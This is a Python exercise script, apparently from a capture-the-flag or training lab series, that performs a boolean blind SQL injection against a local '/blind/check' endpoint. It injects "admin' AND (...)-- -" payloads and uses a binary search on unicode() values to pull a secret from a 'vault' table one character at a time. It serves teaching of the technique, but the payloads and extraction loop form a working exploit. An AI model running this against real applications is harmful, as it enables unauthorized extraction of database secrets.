"""09 Blind SQL injection (boolean): extract data one character at a time
using binary search on unicode() values."""
import requests
from common import BASE, step, show, done

URL = f"{BASE}/blind/check"


def truth(cond: str) -> bool:
    """True when `cond` is true in SQL. 'available: false' means a row was found."""
    payload = f"admin' AND ({cond})-- -"
    return requests.get(URL, params={"username": payload}).json()["available"] is False


step("Calibrate the oracle")
show("1=1", truth("1=1"))
show("1=2", truth("1=2"))

step("Confirm the table we guess exists, then find the value's length")
show("vault exists", truth("(SELECT count(*) FROM vault)>0"))
length = next(n for n in range(1, 100) if truth(f"(SELECT length(secret) FROM vault)={n}"))
show("length", length)

step("Binary-search each character (about 7 requests per char instead of ~95)")
out, requests_made = "", 0
for i in range(1, length + 1):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        requests_made += 1
        if truth(f"unicode(substr((SELECT secret FROM vault),{i},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    out += chr(lo)
show("extracted", out)
show("requests", requests_made)
done(out if out.startswith("FLAG{") else None)
